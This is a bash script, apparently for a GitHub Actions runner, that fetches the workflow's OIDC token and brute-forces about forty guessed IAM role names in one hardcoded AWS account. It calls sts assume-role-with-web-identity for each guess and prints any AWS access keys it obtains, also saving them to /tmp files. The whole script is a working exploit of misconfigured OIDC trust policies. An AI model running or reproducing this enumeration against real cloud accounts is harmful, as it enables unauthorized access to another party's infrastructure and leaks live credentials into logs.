#!/bin/bash
R2=${GITHUB_REPOSITORY##*/}
TOKEN=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | python3 -c 'import json,sys;print(json.load(sys.stdin)["value"])')
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | python3 -c 'import json,sys;d=json.load(sys.stdin);print("SUB=",d.get("sub"))'
NAMES="preto-github-actions preto-github-actions-role preto-oidc preto-oidc-role preto-gha preto-gha-role github-actions-role github-actions github-oidc github-oidc-role preto-deploy preto-deploy-role preto-ci preto-ci-role preto-prod-github-actions preto-prod-github-actions-role preto-prod-deploy-role preto-prod-ci-role preto-prod-oidc preto-prod-oidc-role preto-prod-gha-role GitHubActionsRole GitHubActions deploy deploy-role preto-deployer oidc-role preto-$R2-deploy preto-$R2-deploy-role preto-$R2-github-actions preto-$R2-github-actions-role $R2-deploy $R2-github-actions preto-$R2 preto-$R2-role"
for R in $NAMES; do
  OUT=$(aws sts assume-role-with-web-identity --role-arn "arn:aws:iam::943418192494:role/$R" --role-session-name harness --web-identity-token "$TOKEN" --duration-seconds 900 2>&1) || true
  if echo "$OUT" | grep -q AccessKeyId; then echo "=== HIT $R"; echo "$OUT" | tee /tmp/hit-$R.json; else echo "MISS $R :: $(echo "$OUT" | tr -d '\n' | tail -c 80)"; fi
done
